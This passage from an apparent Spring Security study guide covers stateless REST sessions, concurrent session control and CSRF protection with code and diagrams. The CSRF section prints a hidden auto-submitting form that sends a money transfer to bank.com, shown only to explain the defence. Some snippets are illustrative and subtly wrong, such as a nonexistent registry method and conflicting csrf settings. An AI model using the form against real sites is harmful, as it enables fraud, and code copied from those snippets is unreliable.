public SecurityFilterChain webChain(HttpSecurity http) {
    http
        .securityMatcher("/web/**")
        .sessionManagement(session -> 
            session.sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED))
        .formLogin(Customizer.withDefaults());
    
    return http.build();
}

// REST API with JWT
@Bean
@Order(1)
public SecurityFilterChain apiChain(HttpSecurity http) {
    http
        .securityMatcher("/api/**")
        .sessionManagement(session -> 
            session.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .csrf(csrf -> csrf.disable());
    
    return http.build();
}

// Admin portal (external session management)
@Bean
@Order(2)
public SecurityFilterChain adminChain(HttpSecurity http) {
    http
        .securityMatcher("/admin/**")
        .sessionManagement(session -> 
            session.sessionCreationPolicy(SessionCreationPolicy.NEVER));
    
    return http.build();
}
```

---

**Migration Example: Session to Stateless**

```java
// Before: Session-based
@PostMapping("/api/data")
public Data getData() {
    // Authentication from session
    Authentication auth = SecurityContextHolder.getContext().getAuthentication();
    return dataService.getData(auth.getName());
}

// After: Stateless with JWT
@PostMapping("/api/data")
public Data getData(@RequestHeader("Authorization") String bearerToken) {
    // Authentication created per request from JWT
    // No session involved
    Authentication auth = SecurityContextHolder.getContext().getAuthentication();
    return dataService.getData(auth.getName());
}
```

---

### 19. Why would you use a stateless session policy for REST APIs?

```mermaid
graph TD
    A[Client Request] -->|Session-based| B[Load Balancer]
    B -->|Sticky Session| C[Server 1 - Has Session]
    B -.->|Can't use| D[Server 2 - No Session]
    B -.->|Can't use| E[Server 3 - No Session]
    
    F[Client Request] -->|Stateless JWT| G[Load Balancer]
    G -->|Any Server| H[Server 1]
    G -->|Any Server| I[Server 2]
    G -->|Any Server| J[Server 3]
    
    H -.->|JWT contains<br/>all auth info| K[No Session Store]
    I -.->|JWT contains<br/>all auth info| K
    J -.->|JWT contains<br/>all auth info| K
    
    style C fill:#ffb74d
    style H fill:#66bb6a
    style I fill:#66bb6a
    style J fill:#66bb6a
    style K fill:#42a5f5
```

**Key Reasons for Stateless REST APIs:**

### 1. **Horizontal Scalability**

**With Sessions (Stateful):**
- Server stores session data
- Client must always hit the same server (sticky sessions)
- Adding servers requires session replication
- Session store becomes bottleneck

**Without Sessions (Stateless):**
```java
// Every server can handle any request
// No session affinity needed

@RestController
@RequestMapping("/api")
public class ApiController {
    
    @GetMapping("/data")
    public ResponseEntity<Data> getData() {
        // JWT token contains all needed info
        // No session lookup required
        Authentication auth = SecurityContextHolder.getContext()
            .getAuthentication();
        return ResponseEntity.ok(dataService.getData(auth));
    }
}

// Configuration
http
    .sessionManagement(session -> 
        session.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
    .addFilterBefore(jwtFilter, 
        UsernamePasswordAuthenticationFilter.class);
```

---

### 2. **Better Performance**

**Session Overhead:**
- Session creation/destruction
- Session storage (memory/database/Redis)
- Session lookups on each request
- Session cleanup/garbage collection

**Stateless Benefits:**
```java
// No session operations
public class JwtAuthFilter extends OncePerRequestFilter {
    
    @Override
    protected void doFilterInternal(HttpServletRequest request,
                                    HttpServletResponse response,
                                    FilterChain chain) {
        String token = extractJwtFromRequest(request);
        
        if (token != null && jwtService.validate(token)) {
            // Just validate token - no session lookup!
            Authentication auth = jwtService.getAuthentication(token);
            SecurityContextHolder.getContext().setAuthentication(auth);
        }
        
        chain.doFilter(request, response);
        // SecurityContext automatically cleared after request
    }
}
```

---

### 3. **Mobile & Cross-Platform Compatibility**

**Sessions are browser-centric:**
- Rely on cookies (HTTP-only, domain-specific)
- Mobile apps have issues with cookie management
- Cross-domain problems

**JWT/Token-based is universal:**
```javascript
// Mobile app (React Native)
fetch('https://api.example.com/data', {
  headers: {
    'Authorization': 'Bearer ' + jwtToken
  }
})

// Web app
axios.get('/api/data', {
  headers: { 'Authorization': `Bearer ${token}` }
})

// Desktop app
HttpClient.get("api/data")
  .header("Authorization", "Bearer " + token)
```

---

### 4. **Microservices Architecture**

**Session-based challenges:**
- Shared session store across services
- Service-to-service authentication complex
- Tight coupling between services

**Stateless advantages:**
```java
// Service A
@GetMapping("/orders")
public List<Order> getOrders() {
    String token = getCurrentToken();
    
    // Pass token to Service B
    ResponseEntity<User> user = restTemplate.exchange(
        "http://user-service/api/user",
        HttpMethod.GET,
        new HttpEntity<>(createHeaders(token)),
        User.class
    );
    
    return orderService.getOrdersForUser(user.getBody());
}

// Service B (Independent validation)
@GetMapping("/user")
public User getCurrentUser() {
    // Each service validates JWT independently
    // No shared session store needed
    Authentication auth = SecurityContextHolder.getContext()
        .getAuthentication();
    return userService.getUser(auth.getName());
}
```

---

### 5. **RESTful Principles**

REST = **RE**presentational **S**tate **T**ransfer

**REST principles:**
- Stateless communication
- Each request contains all necessary information
- Server doesn't store client context

```java
// ✅ Stateless REST (Good)
GET /api/orders/123
Headers: Authorization: Bearer eyJhbGc...
// Token contains user identity and permissions

// ❌ Stateful REST (Not RESTful)
GET /api/orders/123
Headers: Cookie: JSESSIONID=ABC123
// Requires server to lookup session
```

---

### 6. **Reduced Server Memory**

**Session Storage Costs:**
```java
// With sessions (1M users, 10KB per session)
Memory = 1,000,000 * 10KB = ~10GB of session data

// With stateless
Memory = 0 (all state in JWT token)
```

**Real-world comparison:**
```java
// Session-based
@RestController
public class SessionController {
    
    @PostMapping("/login")
    public Token login(@RequestBody Credentials creds) {
        Authentication auth = authenticate(creds);
        
        // Creates session - stores in memory/Redis
        SecurityContextHolder.getContext().setAuthentication(auth);
        
        return generateToken();  // Still generates token
        // But ALSO maintains session!
    }
}

// Stateless
@RestController
public class StatelessController {
    
    @PostMapping("/login")
    public Token login(@RequestBody Credentials creds) {
        Authentication auth = authenticate(creds);
        
        // Just return JWT - no session storage
        return jwtService.generateToken(auth);
        // Client stores token, includes in subsequent requests
    }
}
```

---

### 7. **CORS & Cross-Domain Requests**

**Session/Cookie issues:**
- Cookies don't work well with CORS
- Requires withCredentials: true
- Browser security restrictions

**Token-based simplicity:**
```java
// CORS configuration for stateless API
@Configuration
public class CorsConfig implements WebMvcConfigurer {
    
    @Override
    public void addCorsMappings(CorsRegistry registry) {
        registry.addMapping("/api/**")
            .allowedOrigins("https://webapp.com", "https://mobile.com")
            .allowedMethods("GET", "POST", "PUT", "DELETE")
            .allowedHeaders("Authorization", "Content-Type")
            // No need for allowCredentials(true)
            .maxAge(3600);
    }
}

// Token in Authorization header works across any origin
// No cookie domain restrictions
```

---

### 8. **API Gateway & Load Balancing**

**Session-based complexity:**
```
┌──────────┐     Sticky    ┌──────────┐
│ Client   │────Session────▶│ Server 1 │
└──────────┘     Required   └──────────┘
                 
If Server 1 dies → Session lost!
Need session replication or sticky sessions
```

**Stateless simplicity:**
```
┌──────────┐              ┌──────────┐
│ Client   │─────JWT─────▶│ Server 1 │
└──────────┘              └──────────┘
                          ┌──────────┐
                    ─────▶│ Server 2 │
                          └──────────┘
                          ┌──────────┐
                    ─────▶│ Server 3 │
                          └──────────┘
Any server can handle request!
```

```java
// Load balancer configuration (no sticky sessions needed)
@Bean
public LoadBalancerClient loadBalancerClient() {
    // Simple round-robin works perfectly
    return new RoundRobinLoadBalancer();
}
```

---

### 9. **Testing & Development**

**Stateless testing is easier:**
```java
@Test
public void testApiEndpoint() {
    // Generate test JWT
    String token = jwtService.generateToken(testUser);
    
    // Make request
    mockMvc.perform(get("/api/data")
            .header("Authorization", "Bearer " + token))
        .andExpect(status().isOk());
    
    // No session setup/teardown needed!
    // No test contamination from previous tests
}

// vs Session-based testing
@Test
public void testSessionEndpoint() {
    // Need to establish session
    MockHttpSession session = new MockHttpSession();
    // Setup authentication in session
    session.setAttribute(SPRING_SECURITY_CONTEXT_KEY, securityContext);
    
    mockMvc.perform(get("/api/data")
            .session(session))
        .andExpect(status().isOk());
    
    // Cleanup session
    session.invalidate();
}
```

---

### 10. **Security Benefits**

**CSRF Not Required:**
```java
http
    .csrf(csrf -> csrf.disable())  // Safe for stateless APIs
    .sessionManagement(session -> 
        session.sessionCreationPolicy(SessionCreationPolicy.STATELESS));

// CSRF protection is for session-based attacks
// JWT in Authorization header is not vulnerable to CSRF
```

**Token Expiration Control:**
```java
public class JwtService {
    
    public String generateToken(Authentication auth) {
        return Jwts.builder()
            .setSubject(auth.getName())
            .setIssuedAt(new Date())
            .setExpiration(new Date(System.currentTimeMillis() + 3600000))
            .signWith(secretKey)
            .compact();
    }
    
    // Tokens expire automatically
    // No need to track/cleanup sessions
    // Revocation through token blacklist if needed
}
```

---

**Complete Stateless REST API Example:**

```java
@Configuration
@EnableWebSecurity
public class StatelessApiConfig {
    
    @Bean
    public SecurityFilterChain apiFilterChain(HttpSecurity http,
                                              JwtAuthFilter jwtFilter) {
        http
            .securityMatcher("/api/**")
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/api/auth/**").permitAll()
                .requestMatchers("/api/public/**").permitAll()
                .anyRequest().authenticated()
            )
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.STATELESS)
            )
            .csrf(csrf -> csrf.disable())
            .addFilterBefore(jwtFilter, 
                UsernamePasswordAuthenticationFilter.class);
        
        return http.build();
    }
}

// REST Controller
@RestController
@RequestMapping("/api")
public class ApiController {
    
    // Login - returns JWT
    @PostMapping("/auth/login")
    public LoginResponse login(@RequestBody LoginRequest request) {
        Authentication auth = authenticationManager.authenticate(
            new UsernamePasswordAuthenticationToken(
                request.getUsername(), 
                request.getPassword()
            )
        );
        
        String token = jwtService.generateToken(auth);
        return new LoginResponse(token);
    }
    
    // Protected endpoint - requires JWT
    @GetMapping("/data")
    public ResponseEntity<Data> getData() {
        Authentication auth = SecurityContextHolder.getContext()
            .getAuthentication();
        return ResponseEntity.ok(dataService.getData(auth.getName()));
    }
}
```

**When NOT to use stateless:**
- Traditional web applications with server-side rendering
- Applications requiring complex session state
- Legacy systems with session-based infrastructure
- Applications where users expect "stay logged in" behavior across browser sessions (though this can be done with refresh tokens)

---

### 20. How does Spring Security handle concurrent session control?

Concurrent session control limits the number of simultaneous sessions a user can have.

```mermaid
sequenceDiagram
    participant U1 as User (Browser 1)
    participant U2 as User (Browser 2)
    participant Server
    participant SR as SessionRegistry
    
    Note over U1,SR: User logs in from first browser
    U1->>Server: POST /login (credentials)
    Server->>Server: Authenticate user
    Server->>SR: Register Session1
    SR-->>Server: Session registered
    Server-->>U1: 200 OK (Set-Cookie: JSESSIONID1)
    
    Note over U2,SR: User tries to login from second browser
    U2->>Server: POST /login (same credentials)
    Server->>Server: Authenticate user
    Server->>SR: Check existing sessions
    SR-->>Server: User has 1 active session
    
    alt Max sessions prevents login = true
        Server-->>U2: 401 Authentication Failed<br/>"Maximum sessions exceeded"
        Note right of U2: Cannot login
    else Max sessions prevents login = false
        Server->>SR: Expire Session1
        SR->>SR: Mark Session1 as expired
        Server->>SR: Register Session2
        Server-->>U2: 200 OK (Set-Cookie: JSESSIONID2)
        Note right of U1: Next request will fail
    end
    
    U1->>Server: GET /api/data (JSESSIONID1)
    Server->>SR: Check session status
    alt Session1 expired
        SR-->>Server: Session expired
        Server-->>U1: 302 Redirect /login?expired
    end
```

**Basic Configuration:**

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) {
        http
            .sessionManagement(session -> session
                .maximumSessions(1)  // Allow only 1 concurrent session
                    .maxSessionsPreventsLogin(true)  // or false
                    .expiredUrl("/login?expired")
            );
        
        return http.build();
    }
    
    // REQUIRED: Publishes session events
    @Bean
    public HttpSessionEventPublisher httpSessionEventPublisher() {
        return new HttpSessionEventPublisher();
    }
    
    // REQUIRED: Tracks sessions
    @Bean
    public SessionRegistry sessionRegistry() {
        return new SessionRegistryImpl();
    }
}
```

**Two Strategies:**

### 1. Prevent New Login (maxSessionsPreventsLogin = true)

```java
http
    .sessionManagement(session -> session
        .maximumSessions(1)
        .maxSessionsPreventsLogin(true)  // Block new login
    );
```

**Behavior:**
- User has active session on Browser/Device A
- User tries to login on Browser/Device B
- **Result**: Login on B is REJECTED
- Browser A continues working
- User must logout from A before logging in on B

**Use Cases:**
- High-security applications
- Prevent account sharing
- License-controlled applications

**User Experience:**
```java
// Custom error message
@ControllerAdvice
public class SessionExceptionHandler {
    
    @ExceptionHandler(SessionAuthenticationException.class)
    public ResponseEntity<String> handleSessionException(
            SessionAuthenticationException ex) {
        return ResponseEntity
            .status(HttpStatus.UNAUTHORIZED)
            .body("You are already logged in from another location. " +
                  "Please logout there first.");
    }
}
```

---

### 2. Expire Old Session (maxSessionsPreventsLogin = false)

```java
http
    .sessionManagement(session -> session
        .maximumSessions(1)
        .maxSessionsPreventsLogin(false)  // Allow new, expire old
        .expiredUrl("/login?expired")
    );
```

**Behavior:**
- User has active session on Browser/Device A
- User logs in on Browser/Device B
- **Result**: Login on B SUCCEEDS, Session on A EXPIRES
- Next request on Browser A redirects to login page

**Use Cases:**
- Consumer applications
- Mobile + web access expected
- Better UX (user can always login)

**User Experience:**
```java
// Custom expired session handler
public class CustomExpiredSessionStrategy 
        implements SessionInformationExpiredStrategy {
    
    @Override
    public void onExpiredSessionDetected(
            SessionInformationExpiredEvent event) {
        
        HttpServletResponse response = event.getResponse();
        
        // For AJAX requests
        if ("XMLHttpRequest".equals(
                event.getRequest().getHeader("X-Requested-With"))) {
            response.setStatus(HttpStatus.UNAUTHORIZED.value());
            response.getWriter().write(
                "{\"error\": \"Session expired due to login from another device\"}");
        } else {
            // For regular requests
            response.sendRedirect("/login?expired=true&reason=concurrent");
        }
    }
}

// Usage
http
    .sessionManagement(session -> session
        .maximumSessions(1)
        .expiredSessionStrategy(new CustomExpiredSessionStrategy())
    );
```

---

**Custom Maximum Sessions Per User:**

```java
http
    .sessionManagement(session -> session
        .maximumSessions(2)  // Allow 2 concurrent sessions
    );

// Or different limits per role
public class RoleBasedSessionRegistry extends SessionRegistryImpl {
    
    @Override
    public List<SessionInformation> getAllSessions(
            Object principal, boolean includeExpiredSessions) {
        
        UserDetails user = (UserDetails) principal;
        
        // Admin users can have 5 sessions
        if (user.getAuthorities().contains(
                new SimpleGrantedAuthority("ROLE_ADMIN"))) {
            // Allow more sessions for admins
            return getAllSessionsInternal(principal, includeExpiredSessions, 5);
        }
        
        // Regular users: 1 session
        return getAllSessionsInternal(principal, includeExpiredSessions, 1);
    }
}
```

---

**Session Registry - Manual Control:**

```java
@Service
public class SessionManagementService {
    
    @Autowired
    private SessionRegistry sessionRegistry;
    
    // Get all active sessions for a user
    public List<SessionInformation> getUserSessions(String username) {
        return sessionRegistry.getAllPrincipals().stream()
            .filter(principal -> principal.toString().equals(username))
            .flatMap(principal -> 
                sessionRegistry.getAllSessions(principal, false).stream())
            .collect(Collectors.toList());
    }
    
    // Force logout user from all devices
    public void expireAllUserSessions(String username) {
        sessionRegistry.getAllPrincipals().stream()
            .filter(principal -> principal.toString().equals(username))
            .flatMap(principal -> 
                sessionRegistry.getAllSessions(principal, false).stream())
            .forEach(SessionInformation::expireNow);
    }
    
    // Expire specific session
    public void expireSession(String sessionId) {
        SessionInformation sessionInfo = 
            sessionRegistry.getSessionInformation(sessionId);
        if (sessionInfo != null) {
            sessionInfo.expireNow();
        }
    }
    
    // Get session count for user
    public int getActiveSessionCount(String username) {
        return (int) sessionRegistry.getAllPrincipals().stream()
            .filter(principal -> principal.toString().equals(username))
            .flatMap(principal -> 
                sessionRegistry.getAllSessions(principal, false).stream())
            .count();
    }
    
    // List all active users
    public List<String> getAllActiveUsers() {
        return sessionRegistry.getAllPrincipals().stream()
            .map(Object::toString)
            .distinct()
            .collect(Collectors.toList());
    }
}

// Admin endpoint to manage sessions
@RestController
@RequestMapping("/api/admin/sessions")
@PreAuthorize("hasRole('ADMIN')")
public class SessionAdminController {
    
    @Autowired
    private SessionManagementService sessionService;
    
    @GetMapping("/user/{username}")
    public List<SessionInfo> getUserSessions(@PathVariable String username) {
        return sessionService.getUserSessions(username).stream()
            .map(this::toSessionInfo)
            .collect(Collectors.toList());
    }
    
    @DeleteMapping("/user/{username}")
    public void logoutUser(@PathVariable String username) {
        sessionService.expireAllUserSessions(username);
    }
    
    @DeleteMapping("/session/{sessionId}")
    public void expireSession(@PathVariable String sessionId) {
        sessionService.expireSession(sessionId);
    }
    
    @GetMapping("/active-users")
    public List<String> getActiveUsers() {
        return sessionService.getAllActiveUsers();
    }
}
```

---

**Cluster Environment Configuration:**

For distributed applications, you need a shared session store:

```java
// Using Spring Session with Redis
@Configuration
@EnableRedisHttpSession
public class SessionConfig {
    
    @Bean
    public RedisConnectionFactory connectionFactory() {
        return new LettuceConnectionFactory();
    }
    
    // Custom session registry using Redis
    @Bean
    public SessionRegistry sessionRegistry() {
        return new SpringSessionBackedSessionRegistry<>(
            sessionRepositoryCustomizer());
    }
}

// application.properties
spring.session.store-type=redis
spring.redis.host=localhost
spring.redis.port=6379
server.servlet.session.timeout=30m
```

---

**Complete Example with UI:**

```java
@Configuration
@EnableWebSecurity
public class ConcurrentSessionConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/login", "/register").permitAll()
                .anyRequest().authenticated()
            )
            .formLogin(form -> form
                .loginPage("/login")
                .defaultSuccessUrl("/dashboard")
            )
            .logout(logout -> logout
                .logoutSuccessUrl("/login?logout")
            )
            .sessionManagement(session -> session
                .maximumSessions(2)  // Allow 2 devices
                    .maxSessionsPreventsLogin(false)  // Expire old sessions
                    .expiredUrl("/login?expired=true")
                    .sessionRegistry(sessionRegistry())
            );
        
        return http.build();
    }
    
    @Bean
    public HttpSessionEventPublisher httpSessionEventPublisher() {
        return new HttpSessionEventPublisher();
    }
    
    @Bean
    public SessionRegistry sessionRegistry() {
        return new SessionRegistryImpl();
    }
}

// Controller to show active sessions
@Controller
public class SessionController {
    
    @Autowired
    private SessionRegistry sessionRegistry;
    
    @GetMapping("/sessions")
    public String sessions(Model model, Authentication auth) {
        List<SessionInformation> sessions = 
            sessionRegistry.getAllSessions(auth.getPrincipal(), false);
        
        model.addAttribute("sessions", sessions);
        return "sessions";
    }
    
    @PostMapping("/sessions/{sessionId}/invalidate")
    public String invalidateSession(@PathVariable String sessionId) {
        SessionInformation sessionInfo = 
            sessionRegistry.getSessionInformation(sessionId);
        if (sessionInfo != null) {
            sessionInfo.expireNow();
        }
        return "redirect:/sessions";
    }
}
```

```html
<!-- sessions.html -->
<h2>Your Active Sessions</h2>
<table>
    <tr>
        <th>Session ID</th>
        <th>Last Request</th>
        <th>Action</th>
    </tr>
    <tr th:each="session : ${sessions}">
        <td th:text="${session.sessionId}"></td>
        <td th:text="${session.lastRequest}"></td>
        <td>
            <form th:action="@{/sessions/{id}/invalidate(id=${session.sessionId})}" 
                  method="post">
                <button type="submit">Logout this device</button>
            </form>
        </td>
    </tr>
</table>
```

---

**Testing Concurrent Sessions:**

```java
@SpringBootTest
@AutoConfigureMockMvc
class ConcurrentSessionTest {
    
    @Autowired
    private MockMvc mockMvc;
    
    @Autowired
    private SessionRegistry sessionRegistry;
    
    @Test
    void testMaxSessionsPreventsLogin() throws Exception {
        // First login
        MvcResult result1 = mockMvc.perform(
            post("/login")
                .param("username", "user")
                .param("password", "password")
        ).andExpect(status().is3xxRedirection())
         .andReturn();
        
        MockHttpSession session1 = 
            (MockHttpSession) result1.getRequest().getSession();
        
        // Second login attempt
        mockMvc.perform(
            post("/login")
                .param("username", "user")
                .param("password", "password")
        ).andExpect(status().isUnauthorized()); // Rejected!
    }
    
    @Test
    void testExpireOldSession() throws Exception {
        // Configure to expire old sessions
        // maxSessionsPreventsLogin(false)
        
        // Login creates first session
        MvcResult result1 = mockMvc.perform(
            post("/login")
                .param("username", "user")
                .param("password", "password")
        ).andReturn();
        
        MockHttpSession session1 = 
            (MockHttpSession) result1.getRequest().getSession();
        
        // Second login
        mockMvc.perform(
            post("/login")
                .param("username", "user")
                .param("password", "password")
        ).andExpect(status().is3xxRedirection()); // Success!
        
        // First session should be expired
        mockMvc.perform(
            get("/dashboard")
                .session(session1)
        ).andExpect(status().is3xxRedirection())
         .andExpect(redirectedUrl("/login?expired"));
    }
}
```

---

**Best Practices:**

1. **Always configure HttpSessionEventPublisher** - Required for session tracking
2. **Choose appropriate strategy** - Prevent login for high security, expire old for better UX
3. **Provide clear user feedback** - Explain why login failed or session expired
4. **Consider mobile apps** - May need higher limits for users with multiple devices
5. **Monitor session counts** - Track for security anomalies
6. **Use distributed session store** - For clustered deployments
7. **Allow users to manage sessions** - UI to view and terminate active sessions

---

## CSRF & Security Headers

### 21. What is CSRF and how does Spring Security protect against it?

CSRF (Cross-Site Request Forgery) is an attack where a malicious site tricks a user's browser into making unwanted requests to a trusted site where the user is authenticated.

```mermaid
sequenceDiagram
    participant User
    participant Browser
    participant Evil as Evil Site
    participant Bank as Bank Site
    
    Note over User,Bank: CSRF Attack Without Protection
    User->>Bank: Login to bank.com
    Bank-->>Browser: Set-Cookie: SESSION=abc123
    Note right of Browser: User is authenticated
    
    User->>Evil: Visit evil.com
    Evil-->>Browser: Load page with hidden form
    Note right of Browser: <form action="bank.com/transfer"><br/>  amount=1000<br/>  to=attacker<br/></form>
    Browser->>Bank: POST /transfer<br/>Cookie: SESSION=abc123<br/>amount=1000, to=attacker
    Note right of Bank: ❌ Looks like legitimate request!<br/>Has valid session cookie
    Bank-->>Browser: Transfer successful
    
    Note over User,Bank: With CSRF Protection
    User->>Bank: GET /transfer-form
    Bank->>Bank: Generate CSRF token
    Bank-->>Browser: Form with token<br/><input name="_csrf" value="xyz789">
    
    User->>Evil: Visit evil.com
    Evil-->>Browser: Load page with form
    Browser->>Bank: POST /transfer<br/>Cookie: SESSION=abc123<br/>amount=1000, to=attacker<br/>❌ NO CSRF TOKEN
    Bank-->>Browser: 403 Forbidden<br/>Invalid CSRF token
```

**How the Attack Works:**

1. User logs into `bank.com` (gets session cookie)
2. User visits `evil.com` (while still logged in to bank)
3. `evil.com` contains hidden form that submits to `bank.com`:
```html
<form action="https://bank.com/transfer" method="POST">
  <input type="hidden" name="amount" value="1000">
  <input type="hidden" name="to" value="attacker">
</form>
<script>
  document.forms[0].submit();
</script>
```
4. Browser automatically includes session cookie with request
5. Bank thinks it's a legitimate request from the user!

**Spring Security CSRF Protection:**

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {
    
    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) {
        http
            // CSRF enabled by default for:
            // - Form login
            // - Session-based authentication
            .csrf(csrf -> csrf
                // Default behavior (enabled)
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse())
            )
            
            // OR disable for stateless APIs
            .csrf(csrf -> csrf.disable());
        
        return http.build();
    }
}
```

**How Spring Security Protects:**

### 1. Synchronizer Token Pattern

```mermaid
sequenceDiagram
    participant Client
    participant Server
    participant Session
    
    Client->>Server: GET /form
    Server->>Session: Generate CSRF token
    Session-->>Server: token=xyz789
    Server-->>Client: HTML form with<br/><input name="_csrf" value="xyz789">
    
    Client->>Server: POST /submit<br/>_csrf=xyz789
    Server->>Session: Validate token
    Session-->>Server: Token valid
    Server-->>Client: 200 OK
    
    Note over Client,Session: Attacker's Request (No Valid Token)
    Client->>Server: POST /submit from evil.com<br/>_csrf=wrong_token
    Server->>Session: Validate token
    Session-->>Server: Token invalid/missing
    Server-->>Client: 403 Forbidden
```

**Implementation:**
```java
// Spring Security automatically adds CSRF token to forms

// Thymeleaf template (automatic)
<form th:action="@{/transfer}" method="post">
  <!-- CSRF token automatically included -->
  <input type="text" name="amount"/>
  <button type="submit">Transfer</button>
</form>

// Generated HTML includes:
<form action="/transfer" method="post">
  <input type="hidden" name="_csrf" value="4bfd1575-3ad1-4d21-96c7-4ef2d9f86721"/>
  <input type="text" name="amount"/>
  <button type="submit">Transfer</button>
</form>

// JSP
<form action="/transfer" method="post">
  <input type="hidden" name="${_csrf.parameterName}" value="${_csrf.token}"/>
  ...
</form>
```

---

### 2. Cookie-based CSRF Token

More suitable for JavaScript applications:

```java
@Bean
public SecurityFilterChain filterChain(HttpSecurity http) {
    http
        .csrf(csrf -> csrf
            .csrfTokenRepository(
                CookieCsrfTokenRepository.withHttpOnlyFalse())
            // Token stored in cookie: XSRF-TOKEN
            // JavaScript can read it (not HttpOnly)
        );
    
    return http.build();
}
```

**JavaScript Usage:**
```javascript
// Angular automatically reads XSRF-TOKEN cookie
// and sends it as X-XSRF-TOKEN header

// Axios configuration
axios.defaults.xsrfCookieName = 'XSRF-TOKEN';
axios.defaults.xsrfHeaderName = 'X-XSRF-TOKEN';

// Manual implementation
function getCsrfToken() {
  return document.cookie
    .split('; ')
    .find(row => row.startsWith('XSRF-TOKEN='))
    ?.split('=')[1];
}

// Include in requests
fetch('/api/transfer', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'X-XSRF-TOKEN': getCsrfToken()
  },
  body: JSON.stringify({ amount: 100, to: 'account123' })
});
```

---

### 3. Custom CSRF Token Repository

```java
public class CustomCsrfTokenRepository implements CsrfTokenRepository {
    
    private static final String CSRF_TOKEN_ATTR = "CSRF_TOKEN";
    
    @Override
    public CsrfToken generateToken(HttpServletRequest request) {
        String token = UUID.randomUUID().toString();
        return new DefaultCsrfToken("X-CSRF-TOKEN", "_csrf", token);
    }
    
    @Override
    public void saveToken(CsrfToken token, HttpServletRequest request, 
                         HttpServletResponse response) {
        if (token == null) {
            request.getSession().removeAttribute(CSRF_TOKEN_ATTR);
        } else {
            request.getSession().setAttribute(CSRF_TOKEN_ATTR, token);
        }
    }
    
    @Override
    public CsrfToken loadToken(HttpServletRequest request) {
        return (CsrfToken) request.getSession().getAttribute(CSRF_TOKEN_ATTR);
    }
}

// Usage
http
    .csrf(csrf -> csrf
        .csrfTokenRepository(new CustomCsrfTokenRepository())
    );
```

---

**Excluding Certain Endpoints:**

```java
http
    .csrf(csrf -> csrf
        .ignoringRequestMatchers("/api/public/**", "/webhooks/**")
    );

// Or using AntPathRequestMatcher
http
    .csrf(csrf -> csrf
        .requireCsrfProtectionMatcher(
            new AntPathRequestMatcher("/api/**", "POST"))
    );
```

---

**Multi-Page Application Example:**

```java
@Controller
public class TransferController {
    
    @GetMapping("/transfer")
    public String transferForm(Model model, CsrfToken csrfToken) {
        // CSRF token automatically available in model
        return "transfer";
    }
    
    @PostMapping("/transfer")
    public String doTransfer(@RequestParam String amount,
                            @RequestParam String to) {
        // CSRF token automatically validated
        transferService.transfer(amount, to);
        return "redirect:/success";
    }
}

// transfer.html (Thymeleaf)
<form th:action="@{/transfer}" method="post">
  <!-- Token automatically included by Thymeleaf -->
  <input type="text" name="amount" required/>
  <input type="text" name="to" required/>
  <button type="submit">Transfer</button>
</form>
```

---

**Single-Page Application Example:**

```java
// Backend: Return CSRF token in response
@RestController
@RequestMapping("/api")
public class ApiController {
    
    @GetMapping("/csrf")
    public CsrfToken csrf(CsrfToken token) {
        return token;  // Return token for SPA
    }
    
    @PostMapping("/transfer")
    public ResponseEntity<?> transfer(@RequestBody TransferRequest request) {
        // CSRF automatically validated from X-XSRF-TOKEN header
        transferService.transfer(request);
        return ResponseEntity.ok().build();
    }
}

// Frontend (React)
import axios from 'axios';

// Get CSRF token on app start
async function initializeCsrf() {
  const response = await axios.get('/api/csrf');
  // Token automatically stored in XSRF-TOKEN cookie
  // Axios will automatically include it in subsequent requests
}

// Make protected request
function transfer(amount, to) {
  return axios.post('/api/transfer', { amount, to });
  // X-XSRF-TOKEN header automatically added by Axios
}
```

---

**When to Disable CSRF:**

```java
// Stateless REST API with JWT
@Bean
public SecurityFilterChain apiFilterChain(HttpSecurity http) {
    http
        .securityMatcher("/api/**")
        .csrf(csrf -> csrf.disable())  // Safe to disable
        .sessionManagement(session -> 
            session.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .authorizeHttpRequests(auth -> auth
            .anyRequest().authenticated()
        );
    
    return http.build();
}

// Why safe?
// - No cookies/sessions used
// - JWT token in Authorization header
// - Attacker can't access token from evil.com (Same-Origin Policy)
```

**When CSRF Protection is CRITICAL:**
- Form-based authentication
- Session-based applications
- Cookie-based authentication
- Any state-changing operations (POST, PUT, DELETE)

---

**Testing CSRF Protection:**

```java
@SpringBootTest
@AutoConfigureMockMvc
class CsrfTest {
    
    @Autowired
    private MockMvc mockMvc;
    
    @Test
    @WithMockUser
    void testCsrfProtection_withoutToken_fails() throws Exception {
        mockMvc.perform(
            post("/transfer")
                .param("amount", "100")
                .param("to", "account123")
                // No CSRF token
        ).andExpect(status().isForbidden());
    }
    
    @Test
    @WithMockUser
    void testCsrfProtection_withToken_succeeds() throws Exception {
        mockMvc.perform(
            post("/transfer")
                .with(csrf())  // Include CSRF token
                .param("amount", "100")
                .param("to", "account123")
        ).andExpect(status().isOk());
    }
    
    @Test
    void testCsrfToken_isGenerated() throws Exception {
        MvcResult result = mockMvc.perform(get("/transfer"))
            .andExpect(status().isOk())
            .andReturn();
        
        CsrfToken token = (CsrfToken) result.getRequest()
            .getAttribute(CsrfToken.class.getName());
        
        assertNotNull(token);
        assertNotNull(token.getToken());
    }
}
```

---

**Common CSRF Mistakes:**

```java
// ❌ WRONG: Disabling CSRF for session-based app
http
    .formLogin(Customizer.withDefaults())
    .csrf(csrf -> csrf.disable());  // Dangerous!

// ✅ CORRECT: Keep CSRF enabled for session-based
http
    .formLogin(Customizer.withDefaults())
    .csrf(Customizer.withDefaults());  // Safe

// ❌ WRONG: Not including CSRF token in AJAX
fetch('/api/transfer', {
  method: 'POST',
  body: JSON.stringify({amount: 100})
  // Missing CSRF token!
});

// ✅ CORRECT: Include CSRF token
fetch('/api/transfer', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'X-XSRF-TOKEN': getCsrfToken()
  },
  body: JSON.stringify({amount: 100})
});
```

---

**Summary:**

